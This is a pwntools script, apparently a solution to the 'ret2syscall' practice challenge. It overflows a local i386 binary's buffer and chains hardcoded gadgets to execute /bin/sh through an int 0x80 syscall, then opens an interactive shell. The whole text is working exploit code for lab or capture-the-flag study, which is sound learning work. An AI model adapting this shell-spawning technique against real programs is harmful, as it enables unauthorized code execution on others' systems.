from pwn import *

context.arch = 'i386'

elf = ELF('./ret2syscall')
binsh = next(elf.search(b'/bin/sh'))

pop_eax = 0x080bb196
pop_edx_ecx_ebx = 0x0806eb90
int_0x80 = 0x08049421
offset = 0x70

p = process('./ret2syscall')
payload = flat([
    b'A' * offset,
    pop_eax,
    0xb,
    pop_edx_ecx_ebx,
    0,
    0,
    binsh,
    int_0x80,
])
p.sendline(payload)
p.interactive()